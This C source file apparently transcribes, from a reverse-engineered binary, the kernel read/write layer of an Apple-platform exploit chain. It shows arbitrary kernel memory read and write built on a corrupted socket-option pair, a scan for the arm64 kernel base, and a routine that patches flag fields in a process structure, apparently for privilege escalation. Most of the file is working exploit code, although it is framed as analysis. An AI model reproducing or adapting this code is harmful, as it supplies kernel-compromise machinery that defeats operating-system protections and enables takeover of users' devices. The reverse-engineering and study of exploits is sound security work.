//
//  ax_krw.c
//  M011 step 1 — kread / kwrite layer, host-portable core.
//
//  Literal transcription of the Tips routines listed in ax_krw.h.  The only
//  deliberate deviations are marked D1..D4 in analysis/kernel/KRW_IMPL.md §13
//  and repeated next to the code:
//
//    D1  void-returning original routines report a status here; side effects
//        are unchanged (a failed chunk still leaves the buffer untouched).
//    D2  an invalid address returns AX_KRW_ERR_INVALID_ADDRESS instead of
//        raising an Objective-C exception; the optional hook can restore the
//        original behaviour.
//    D3  the kernel-base scan takes an explicit step budget; the original
//        loop has no visible bound.
//    D4  locks are injected; the original hard-codes pthread_mutex_t at
//        0x100eadf10 and the optional flock fd at 0x100eadf50.
//
#include "ax_krw.h"

#include <string.h>

/* ------------------------------------------------------------------ */
/* Small helpers                                                       */
/* ------------------------------------------------------------------ */

static uint64_t ax_krw_page_align_down(uint64_t addr)
{
    return addr & ~(AX_KRW_PAGE - 1);
}

static void ax_krw_lock(ax_krw_t *krw)
{
    if (krw->ops.lock) {
        krw->ops.lock(krw->lock_ctx);
    }
}

static void ax_krw_flock_ex(ax_krw_t *krw)
{
    if (krw->ops.lock_fd && krw->ops.flock_fn) {
        int fd = krw->ops.lock_fd(krw->lock_ctx);
        if (fd != 0) {
            (void)krw->ops.flock_fn(fd, AX_KRW_LOCK_EX);
        }
    }
}

static void ax_krw_flock_un(ax_krw_t *krw)
{
    if (krw->ops.lock_fd && krw->ops.flock_fn) {
        int fd = krw->ops.lock_fd(krw->lock_ctx);
        if (fd != 0) {
            (void)krw->ops.flock_fn(fd, AX_KRW_LOCK_UN);
        }
    }
}

static void ax_krw_unlock(ax_krw_t *krw)
{
    if (krw->ops.unlock) {
        krw->ops.unlock(krw->lock_ctx);
    }
}

static bool ax_krw_ready(const ax_krw_t *krw)
{
    return krw != NULL && krw->fd_stage != 0 && krw->fd_payload != 0 &&
           krw->ops.getsockopt_opt != NULL && krw->ops.setsockopt_opt != NULL;
}

static ax_krw_status_t ax_krw_invalid_address(ax_krw_t *krw, uint64_t addr,
                                              uint64_t tag)
{
    krw->invalid_addresses++;
    krw->last_status = AX_KRW_ERR_INVALID_ADDRESS;
    if (krw->on_invalid_address) {
        krw->on_invalid_address(krw->lock_ctx, addr, tag);
    }
    return AX_KRW_ERR_INVALID_ADDRESS;
}

/* 0x100512994..0x1005129b0 — tag != 0 guard.
 * Transcribed from the instruction stream; the exact PAC bit semantics are
 * INFERRED (the tag path is only used by the 0x10083xxxx family). */
static bool ax_krw_tag_is_valid(uint64_t addr, uint64_t tag)
{
    uint64_t cleared = tag & ~AX_KRW_TAG_CLEAR_BIT;
    bool not_reject_a = (tag != AX_KRW_TAG_REJECT_A);
    bool not_reject_b = (cleared != AX_KRW_TAG_REJECT_B);

    if (!(not_reject_a || not_reject_b)) {
        return false;
    }
    if (((addr ^ tag) & tag) != 0) {
        return false;
    }
    return true;
}

/* ------------------------------------------------------------------ */
/* Init                                                                */
/* ------------------------------------------------------------------ */

void ax_krw_state_init(ax_krw_t *krw, const ax_krw_host_ops_t *ops,
                       void *lock_ctx)
{
    if (!krw) {
        return;
    }
    memset(krw, 0, sizeof(*krw));
    if (ops) {
        krw->ops = *ops;
    }
    krw->lock_ctx = lock_ctx;
    krw->last_status = AX_KRW_OK;
}

void ax_krw_ops_from_physrw(ax_krw_host_ops_t *out,
                            const ax_physrw_host_ops_t *physrw_ops)
{
    if (!out) {
        return;
    }
    memset(out, 0, sizeof(*out));
    if (!physrw_ops) {
        return;
    }
    out->getsockopt_opt = physrw_ops->getsockopt_int;
    out->setsockopt_opt = physrw_ops->setsockopt_int;
}

/* 0x10050f860 */
bool ax_krw_init(ax_krw_t *krw, int fd_stage, int fd_payload,
                 uint64_t kernel_base, uint64_t kernel_base_aux)
{
    uint32_t magic = 0;
    ax_krw_status_t rc;

    if (!krw || kernel_base == 0) {
        return false;
    }

    krw->fd_stage = fd_stage;              /* 0x1010d8f48 */
    krw->fd_payload = fd_payload;          /* 0x1010d8f4c */
    krw->kernel_base = kernel_base;        /* 0x1010d8f38 */
    krw->kernel_base_aux = kernel_base_aux;/* 0x1010d8f40 */

    krw->busy = true;                      /* 0x1010622e8 = 1 */
    rc = ax_krw_read_chunk(krw, kernel_base, &magic, 4);
    krw->busy = false;

    if (rc != AX_KRW_OK) {
        krw->last_status = AX_KRW_ERR_MAGIC;
        return false;
    }
    if (magic != AX_KRW_MH_MAGIC_64) {
        krw->last_status = AX_KRW_ERR_MAGIC;
        return false;
    }
    krw->last_status = AX_KRW_OK;
    return true;
}

/* ------------------------------------------------------------------ */
/* 0x1005128e4 — stage_addr                                            */
/* ------------------------------------------------------------------ */

ax_krw_status_t ax_krw_stage_addr(ax_krw_t *krw, uint64_t addr, uint64_t tag)
{
    struct {
        uint64_t addr;
        uint64_t zero0;
        uint64_t zero1;
        uint64_t zero2;
    } staged;

    if (!krw) {
        return AX_KRW_ERR_ARG;
    }

    if (tag == 0) {
        if (addr <= AX_KRW_LAST_USER_ADDRESS) {
            return ax_krw_invalid_address(krw, addr, tag);
        }
    } else if (!ax_krw_tag_is_valid(addr, tag)) {
        return ax_krw_invalid_address(krw, addr, tag);
    }

    if (!ax_krw_ready(krw)) {
        krw->last_status = AX_KRW_ERR_NOT_READY;
        return AX_KRW_ERR_NOT_READY;
    }

    staged.addr = addr;
    staged.zero0 = 0;
    staged.zero1 = 0;
    staged.zero2 = 0;

    krw->stage_calls++;
    if (krw->ops.setsockopt_opt(krw->fd_stage, AX_KRW_SO_LEVEL,
                                AX_KRW_SO_OPTNAME, &staged,
                                (uint32_t)sizeof(staged)) != 0) {
        krw->sockopt_failures++;
        krw->last_status = AX_KRW_ERR_SOCKOPT;
        return AX_KRW_ERR_SOCKOPT;
    }
    krw->last_status = AX_KRW_OK;
    return AX_KRW_OK;
}

/* ------------------------------------------------------------------ */
/* 0x10050e32c — kread_chunk                                           */
/* ------------------------------------------------------------------ */

ax_krw_status_t ax_krw_read_chunk(ax_krw_t *krw, uint64_t addr, void *buf,
                                  uint32_t len)
{
    ax_krw_status_t rc;
    uint32_t out_len;

    if (!krw || (!buf && len != 0)) {
        return AX_KRW_ERR_ARG;
    }

    ax_krw_lock(krw);                      /* 0x10050e364, before the check */
    if (len == 0 || len > AX_KRW_CHUNK) {
        ax_krw_unlock(krw);
        krw->last_status = AX_KRW_ERR_ARG;
        return AX_KRW_ERR_ARG;
    }
    if (!ax_krw_ready(krw)) {
        ax_krw_unlock(krw);
        krw->last_status = AX_KRW_ERR_NOT_READY;
        return AX_KRW_ERR_NOT_READY;
    }

    ax_krw_flock_ex(krw);
    rc = ax_krw_stage_addr(krw, addr, 0);
    if (rc != AX_KRW_OK) {
        ax_krw_flock_un(krw);
        ax_krw_unlock(krw);
        return rc;
    }

    out_len = len;
    krw->read_chunks++;
    if (krw->ops.getsockopt_opt(krw->fd_payload, AX_KRW_SO_LEVEL,
                                AX_KRW_SO_OPTNAME, buf, &out_len) != 0) {
        krw->sockopt_failures++;
        rc = AX_KRW_ERR_SOCKOPT;
    } else {
        rc = AX_KRW_OK;
    }

    ax_krw_flock_un(krw);
    ax_krw_unlock(krw);
    krw->last_status = rc;
    return rc;
}

/* ------------------------------------------------------------------ */
/* 0x10050e79c — kread                                                 */
/* ------------------------------------------------------------------ */

ax_krw_status_t ax_krw_read(ax_krw_t *krw, uint64_t addr, void *buf,
                            uint64_t len)
{
    uint64_t off = 0;
    ax_krw_status_t rc = AX_KRW_OK;

    if (!krw || (!buf && len != 0)) {
        return AX_KRW_ERR_ARG;
    }

    while (off < len) {
        uint64_t page_left = AX_KRW_PAGE - ((addr + off) & (AX_KRW_PAGE - 1));
        uint64_t chunk = len - off;
        ax_krw_status_t step;

        if (chunk > page_left) {
            chunk = page_left;
        }
        if (chunk > AX_KRW_CHUNK) {
            chunk = AX_KRW_CHUNK;
        }

        step = ax_krw_read_chunk(krw, addr + off, (uint8_t *)buf + off,
                                 (uint32_t)chunk);
        if (step != AX_KRW_OK && rc == AX_KRW_OK) {
            rc = step;
        }
        off += chunk;
    }

    krw->last_status = rc;
    return rc;
}

/* 0x10050e2cc / 0x10050e2fc / 0x10050e4a0 */
uint64_t ax_krw_read64(ax_krw_t *krw, uint64_t addr)
{
    uint64_t value = 0;
    (void)ax_krw_read_chunk(krw, addr, &value, 8);
    return value;
}

uint32_t ax_krw_read32(ax_krw_t *krw, uint64_t addr)
{
    uint32_t value = 0;
    (void)ax_krw_read_chunk(krw, addr, &value, 4);
    return value;
}

uint16_t ax_krw_read16(ax_krw_t *krw, uint64_t addr)
{
    uint16_t value = 0;
    (void)ax_krw_read_chunk(krw, addr, &value, 2);
    return value;
}

/* 0x10050e930 */
ax_krw_status_t ax_krw_read8loop(ax_krw_t *krw, uint64_t addr, void *buf,
                                 uint64_t len)
{
    uint64_t off = 0;
    ax_krw_status_t rc = AX_KRW_OK;

    if (!krw || (!buf && len != 0)) {
        return AX_KRW_ERR_ARG;
    }

    while (off < len) {
        uint8_t window[8] = {0};
        uint64_t remaining = len - off;
        uint64_t take = remaining < 8 ? remaining : 8;
        ax_krw_status_t step;

        /* The original always reads a full 8 bytes, then copies `take`. */
        step = ax_krw_read_chunk(krw, addr + off, window, 8);
        if (step != AX_KRW_OK && rc == AX_KRW_OK) {
            rc = step;
        }
        memcpy((uint8_t *)buf + off, window, (size_t)take);
        off += 8;
    }

    krw->last_status = rc;
    return rc;
}

/* 0x10050e9fc */
bool ax_krw_read_tag(ax_krw_t *krw, uint64_t addr, void *buf, uint64_t len,
                     uint64_t tag)
{
    uint64_t off = 0;

    if (!krw || !buf || len == 0) {
        return false;
    }
    if (tag == 0) {
        if (addr <= AX_KRW_LAST_USER_ADDRESS) {
            (void)ax_krw_invalid_address(krw, addr, tag);
            return false;
        }
    } else if (!ax_krw_tag_is_valid(addr, tag)) {
        (void)ax_krw_invalid_address(krw, addr, tag);
        return false;
    }

    while (off < len) {
        uint64_t page_left = AX_KRW_PAGE - ((addr + off) & (AX_KRW_PAGE - 1));
        uint64_t chunk = len - off;
        uint32_t out_len;
        ax_krw_status_t rc;

        if (chunk > page_left) {
            chunk = page_left;
        }
        if (chunk > AX_KRW_CHUNK) {
            chunk = AX_KRW_CHUNK;
        }

        ax_krw_lock(krw);
        if (!ax_krw_ready(krw)) {
            ax_krw_unlock(krw);
            memset(buf, 0, (size_t)len);
            return false;
        }
        ax_krw_flock_ex(krw);
        rc = ax_krw_stage_addr(krw, addr + off, tag);
        if (rc != AX_KRW_OK) {
            ax_krw_flock_un(krw);
            ax_krw_unlock(krw);
            memset(buf, 0, (size_t)len);
            return false;
        }

        out_len = (uint32_t)chunk;
        krw->read_chunks++;
        if (krw->ops.getsockopt_opt(krw->fd_payload, AX_KRW_SO_LEVEL,
                                    AX_KRW_SO_OPTNAME,
                                    (uint8_t *)buf + off, &out_len) != 0 ||
            out_len != (uint32_t)chunk) {
            krw->sockopt_failures++;
            ax_krw_flock_un(krw);
            ax_krw_unlock(krw);
            memset(buf, 0, (size_t)len);
            krw->last_status = AX_KRW_ERR_SHORT_READ;
            return false;
        }

        ax_krw_flock_un(krw);
        ax_krw_unlock(krw);
        off += chunk;
    }

    krw->last_status = AX_KRW_OK;
    return true;
}

/* ------------------------------------------------------------------ */
/* 0x10050f704 — kwrite_chunk                                          */
/* ------------------------------------------------------------------ */

ax_krw_status_t ax_krw_write_chunk(ax_krw_t *krw, uint64_t addr,
                                   const void *buf32)
{
    ax_krw_status_t rc;

    if (!krw || !buf32) {
        return AX_KRW_ERR_ARG;
    }

    ax_krw_lock(krw);
    if (!ax_krw_ready(krw)) {
        ax_krw_unlock(krw);
        krw->last_status = AX_KRW_ERR_NOT_READY;
        return AX_KRW_ERR_NOT_READY;
    }

    ax_krw_flock_ex(krw);
    rc = ax_krw_stage_addr(krw, addr, 0);
    if (rc != AX_KRW_OK) {
        ax_krw_flock_un(krw);
        ax_krw_unlock(krw);
        return rc;
    }

    krw->write_chunks++;
    if (krw->ops.setsockopt_opt(krw->fd_payload, AX_KRW_SO_LEVEL,
                                AX_KRW_SO_OPTNAME, buf32, AX_KRW_CHUNK) != 0) {
        krw->sockopt_failures++;
        rc = AX_KRW_ERR_SOCKOPT;
    } else {
        rc = AX_KRW_OK;
    }

    ax_krw_flock_un(krw);
    ax_krw_unlock(krw);
    krw->last_status = rc;
    return rc;
}

/* 0x10050e528 — 32-byte window read/modify/write. */
ax_krw_status_t ax_krw_write_chunk_rmw(ax_krw_t *krw, uint64_t addr,
                                       const void *buf, uint32_t len)
{
    uint8_t window[AX_KRW_CHUNK];
    uint64_t skew = 0;
    uint64_t base;
    uint32_t out_len;
    ax_krw_status_t rc;

    if (!krw || (!buf && len != 0)) {
        return AX_KRW_ERR_ARG;
    }

    ax_krw_lock(krw);
    if (len > AX_KRW_CHUNK) {
        ax_krw_unlock(krw);
        krw->last_status = AX_KRW_ERR_ARG;
        return AX_KRW_ERR_ARG;
    }
    if (!ax_krw_ready(krw)) {
        ax_krw_unlock(krw);
        krw->last_status = AX_KRW_ERR_NOT_READY;
        return AX_KRW_ERR_NOT_READY;
    }

    ax_krw_flock_ex(krw);

    /* 0x10050e610: skew only when (addr + 0x1f) leaves the 16 KiB page. */
    if (((addr + AX_KRW_RMW_LAST_BYTE) ^ addr) >= AX_KRW_PAGE) {
        skew = (uint64_t)(AX_KRW_CHUNK - len);
    }
    /* 0x10050e63c: base = (addr & ~skew) - (skew & ~addr). */
    base = (addr & ~skew) - (skew & ~addr);

    memset(window, 0, sizeof(window));
    rc = ax_krw_stage_addr(krw, base, 0);
    if (rc != AX_KRW_OK) {
        ax_krw_flock_un(krw);
        ax_krw_unlock(krw);
        return rc;
    }

    out_len = AX_KRW_CHUNK;
    krw->read_chunks++;
    if (krw->ops.getsockopt_opt(krw->fd_payload, AX_KRW_SO_LEVEL,
                                AX_KRW_SO_OPTNAME, window, &out_len) != 0) {
        krw->sockopt_failures++;
        ax_krw_flock_un(krw);
        ax_krw_unlock(krw);
        krw->last_status = AX_KRW_ERR_SOCKOPT;
        return AX_KRW_ERR_SOCKOPT;
    }

    memcpy(window + skew, buf, len);

    rc = ax_krw_stage_addr(krw, base, 0);
    if (rc != AX_KRW_OK) {
        ax_krw_flock_un(krw);
        ax_krw_unlock(krw);
        return rc;
    }

    krw->write_chunks++;
    if (krw->ops.setsockopt_opt(krw->fd_payload, AX_KRW_SO_LEVEL,
                                AX_KRW_SO_OPTNAME, window,
                                AX_KRW_CHUNK) != 0) {
        krw->sockopt_failures++;
        rc = AX_KRW_ERR_SOCKOPT;
    } else {
        rc = AX_KRW_OK;
    }

    ax_krw_flock_un(krw);
    ax_krw_unlock(krw);
    krw->last_status = rc;
    return rc;
}

/* ------------------------------------------------------------------ */
/* 0x10050f50c — kwrite                                                */
/* ------------------------------------------------------------------ */

ax_krw_status_t ax_krw_write(ax_krw_t *krw, uint64_t addr, const void *buf,
                             uint64_t len)
{
    uint64_t off = 0;
    ax_krw_status_t rc = AX_KRW_OK;

    if (!krw || (!buf && len != 0)) {
        return AX_KRW_ERR_ARG;
    }
    if (len < AX_KRW_CHUNK) {
        /* 0x10050f54c: the original returns without writing anything. */
        krw->last_status = AX_KRW_OK;
        return AX_KRW_OK;
    }

    while (len - off >= AX_KRW_CHUNK) {
        ax_krw_status_t step = ax_krw_write_chunk(krw, addr + off,
                                                  (const uint8_t *)buf + off);
        if (step != AX_KRW_OK && rc == AX_KRW_OK) {
            rc = step;
        }
        off += AX_KRW_CHUNK;
    }

    if (off < len) {
        uint8_t window[AX_KRW_CHUNK];
        uint64_t remaining = len - off;
        uint64_t tail = addr + len - AX_KRW_CHUNK;
        ax_krw_status_t step;

        step = ax_krw_read8loop(krw, tail, window, AX_KRW_CHUNK);
        if (step != AX_KRW_OK && rc == AX_KRW_OK) {
            rc = step;
        }
        memcpy(window + (AX_KRW_CHUNK - remaining),
               (const uint8_t *)buf + off, (size_t)remaining);
        step = ax_krw_write_chunk(krw, tail, window);
        if (step != AX_KRW_OK && rc == AX_KRW_OK) {
            rc = step;
        }
    }

    krw->last_status = rc;
    return rc;
}

/* 0x10050e4d0 / 0x10050e4fc / 0x10050e770 */
ax_krw_status_t ax_krw_write64(ax_krw_t *krw, uint64_t addr, uint64_t value)
{
    return ax_krw_write_chunk_rmw(krw, addr, &value, 8);
}

ax_krw_status_t ax_krw_write32(ax_krw_t *krw, uint64_t addr, uint32_t value)
{
    return ax_krw_write_chunk_rmw(krw, addr, &value, 4);
}

ax_krw_status_t ax_krw_write16(ax_krw_t *krw, uint64_t addr, uint16_t value)
{
    return ax_krw_write_chunk_rmw(krw, addr, &value, 2);
}

/* 0x10050e868 */
ax_krw_status_t ax_krw_write_loop(ax_krw_t *krw, uint64_t addr,
                                  const void *buf, uint64_t len)
{
    uint64_t off = 0;
    ax_krw_status_t rc = AX_KRW_OK;

    if (!krw || (!buf && len != 0)) {
        return AX_KRW_ERR_ARG;
    }

    while (off < len) {
        uint64_t chunk = len - off;
        ax_krw_status_t step;

        if (chunk > AX_KRW_CHUNK) {
            chunk = AX_KRW_CHUNK;
        }
        step = ax_krw_write_chunk_rmw(krw, addr + off,
                                      (const uint8_t *)buf + off,
                                      (uint32_t)chunk);
        if (step != AX_KRW_OK && rc == AX_KRW_OK) {
            rc = step;
        }
        off += chunk;
    }

    krw->last_status = rc;
    return rc;
}

/* 0x10050ed44 — masked 8-byte RMW for the tail. */
ax_krw_status_t ax_krw_write_masked(ax_krw_t *krw, uint64_t addr,
                                    const void *buf, uint64_t len)
{
    uint64_t off = 0;
    ax_krw_status_t rc = AX_KRW_OK;

    if (!krw || (!buf && len != 0)) {
        return AX_KRW_ERR_ARG;
    }

    while (off < len) {
        uint8_t fresh[8] = {0};
        uint64_t remaining = len - off;
        uint64_t take = remaining < 8 ? remaining : 8;
        /* ARM64 LSL by 64 yields 0; C shifts by 64 are undefined, so the
         * full-width case is spelled out. */
        uint64_t mask = (take >= 8) ? 0 : (~(uint64_t)0 << (take * 8));
        uint64_t old_value = 0;
        uint64_t new_value;
        uint64_t combined;
        ax_krw_status_t step;

        memcpy(fresh, (const uint8_t *)buf + off, (size_t)take);
        step = ax_krw_read_chunk(krw, addr + off, &old_value, 8);
        if (step != AX_KRW_OK && rc == AX_KRW_OK) {
            rc = step;
        }
        memcpy(&new_value, fresh, sizeof(new_value));

        /* (old & mask) | (new & ~mask); the original builds the same value
         * through an obfuscated (~mask) sequence at 0x10050ee30. */
        combined = (old_value & mask) | (new_value & ~mask);

        step = ax_krw_write_chunk_rmw(krw, addr + off, &combined, 8);
        if (step != AX_KRW_OK && rc == AX_KRW_OK) {
            rc = step;
        }
        off += 8;
    }

    krw->last_status = rc;
    return rc;
}

/* ------------------------------------------------------------------ */
/* 0x10050db90 — kernel base scan                                      */
/* ------------------------------------------------------------------ */

bool ax_krw_scan_kernel_base(ax_krw_t *krw, uint64_t start, uint64_t max_steps,
                             uint64_t *base_out)
{
    uint64_t candidate;
    uint64_t steps = 0;
    uint64_t limit = max_steps ? max_steps : 0x10000ull;

    if (!krw) {
        return false;
    }

    candidate = ax_krw_page_align_down(start);   /* 0x10050db94..0x10050dba0 */
    krw->kernel_base = candidate;                /* 0x1010d8f38 */

    while (steps < limit) {
        uint64_t header = 0;

        (void)ax_krw_read_chunk(krw, candidate, &header, 8);
        if (header == AX_KRW_MACH_HEADER_ARM64) {
            krw->kernel_base = candidate;
            if (base_out) {
                *base_out = candidate;
            }
            krw->last_status = AX_KRW_OK;
            return true;
        }

        if (candidate < AX_KRW_SCAN_STEP) {
            break;
        }
        candidate -= AX_KRW_SCAN_STEP;           /* 0x10050dbf8 */
        krw->kernel_base = candidate;
        steps++;
    }

    krw->last_status = AX_KRW_ERR_NOT_FOUND;
    return false;
}

/* 0x100512418 */
uint64_t ax_krw_derive_kread_base(const void *mapped_slot, uint32_t struct_off)
{
    uint64_t raw;

    if (!mapped_slot) {
        return 0;
    }
    memcpy(&raw, (const uint8_t *)mapped_slot + struct_off + 8, sizeof(raw));
    return raw - struct_off;
}

/* ------------------------------------------------------------------ */
/* 0x10050de84..0x10050dfd4 — orchestrator flag patch                  */
/* ------------------------------------------------------------------ */
//
// Instruction map (all CONFIRMED_STATIC, see KRW_IMPL.md §14.1):
//
//   0x10050de88  ldr  x8, [x23, #0x310]      x8 = *(u64 *)0x101062310
//   0x10050de8c  ldr  w9, [x22]              w9 = field offset
//   0x10050de98  add  x0, x8, x9             p + f
//   0x10050dea4  bl   kread_chunk
//   0x10050deac  ldr  x8, [x21, #0x318]      x8 = kread_base
//   0x10050deb8  add  x0, x8, x9             q + f
//   0x10050dec4  bl   kread_chunk
//   0x10050decc  cmp/ccmp/cset               fail if p == 0 || q == 0
//   0x10050df58  mov/movk x27, #0x1001       x27 = 0x0000100100001001
//   0x10050df60  add  x9, x25, x27           v1 + ADDEND
//   0x10050df74  bl   kwrite_chunk_rmw       p[f] = v1 + ADDEND
//   0x10050df84  add  x0, x8, x9, lsl #1     (q ^ f) + 2*(q & f) == q + f
//   0x10050df94  add  x8, x9, x8, lsl #1     same identity for the value
//   0x10050dfa4  bl   kwrite_chunk_rmw       q[f] = v2 + ADDEND
//   0x10050dfc4  add  x0, x8, #8             q + t + 8
//   0x10050dfcc  bl   kwrite_chunk_rmw       *(u64 *)(q + t + 8) = 0
//
// The two "xor + 2*and" sequences are the carry-save form of an addition
// (a + b == (a ^ b) + 2*(a & b)); the compiler emitted them instead of a
// plain add for the address and the value.
//
ax_krw_status_t ax_krw_patch_flags(ax_krw_t *krw, uint64_t proc_ptr,
                                   uint32_t field_off, uint32_t tail_off)
{
    uint64_t v1 = 0;
    uint64_t v2 = 0;
    uint64_t zero = 0;
    ax_krw_status_t st;

    if (!krw) {
        return AX_KRW_ERR_ARG;
    }

    /* 0x10050decc..0x10050dee8 — either pointer being zero takes the
     * failure epilogue; nothing is written. */
    if (proc_ptr == 0 || krw->kread_base == 0) {
        krw->last_status = AX_KRW_ERR_NOT_READY;
        return AX_KRW_ERR_NOT_READY;
    }

    /* 0x10050de98 / 0x10050deb8 — read the same field from both objects. */
    st = ax_krw_read_chunk(krw, proc_ptr + field_off, &v1, 8);
    if (st != AX_KRW_OK) {
        return st;
    }
    st = ax_krw_read_chunk(krw, krw->kread_base + field_off, &v2, 8);
    if (st != AX_KRW_OK) {
        return st;
    }

    /* 0x10050df60..0x10050df74 — first addend, 8-byte RMW window. */
    v1 += AX_KRW_FLAG_ADDEND;
    st = ax_krw_write_chunk_rmw(krw, proc_ptr + field_off, &v1, 8);
    if (st != AX_KRW_OK) {
        return st;
    }

    /* 0x10050df94..0x10050dfa4 — second addend. */
    v2 += AX_KRW_FLAG_ADDEND;
    st = ax_krw_write_chunk_rmw(krw, krw->kread_base + field_off, &v2, 8);
    if (st != AX_KRW_OK) {
        return st;
    }

    /* 0x10050dfc4..0x10050dfcc — clear the tail word. */
    return ax_krw_write_chunk_rmw(krw, krw->kread_base + tail_off + 8, &zero,
                                  8);
}

/* ------------------------------------------------------------------ */
/* Names                                                               */
/* ------------------------------------------------------------------ */

const char *ax_krw_status_name(ax_krw_status_t status)
{
    switch (status) {
    case AX_KRW_OK:                  return "OK";
    case AX_KRW_ERR_ARG:             return "ERR_ARG";
    case AX_KRW_ERR_INVALID_ADDRESS: return "ERR_INVALID_ADDRESS";
    case AX_KRW_ERR_NOT_READY:       return "ERR_NOT_READY";
    case AX_KRW_ERR_SOCKOPT:         return "ERR_SOCKOPT";
    case AX_KRW_ERR_SHORT_READ:      return "ERR_SHORT_READ";
    case AX_KRW_ERR_MAGIC:           return "ERR_MAGIC";
    case AX_KRW_ERR_NOT_FOUND:       return "ERR_NOT_FOUND";
    }
    return "ERR_UNKNOWN";
}
